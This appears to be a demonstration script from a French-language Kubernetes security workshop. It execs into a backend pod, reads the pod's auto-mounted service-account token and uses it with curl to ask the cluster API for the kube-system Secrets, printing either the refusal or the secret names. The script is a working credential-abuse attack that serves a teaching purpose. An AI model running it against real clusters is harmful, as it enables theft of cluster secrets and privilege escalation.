#!/usr/bin/env bash
# =============================================================================
# Atelier 06 : l'attaque du jeton de pod (démonstration)
#     bash scripts/voler-jeton.sh
# Depuis le pod du backend, avec le jeton monté automatiquement dans le pod,
# le script demande à l'API Kubernetes la liste des Secrets de kube-system.
# Il affiche soit le message de refus, soit le nom des Secrets obtenus.
# =============================================================================
set -uo pipefail

kubectl exec -n campus deploy/campus-backend -- sh -c '
  # Dossier où Kubernetes monte le jeton du pod et le certificat du cluster
  SA=/var/run/secrets/kubernetes.io/serviceaccount
  # Appel à l API, en présentant le jeton du pod
  curl -s --cacert $SA/ca.crt -H "Authorization: Bearer $(cat $SA/token)" \
    https://kubernetes.default.svc/api/v1/namespaces/kube-system/secrets' \
  | jq -r '.message // .items[].metadata.name'
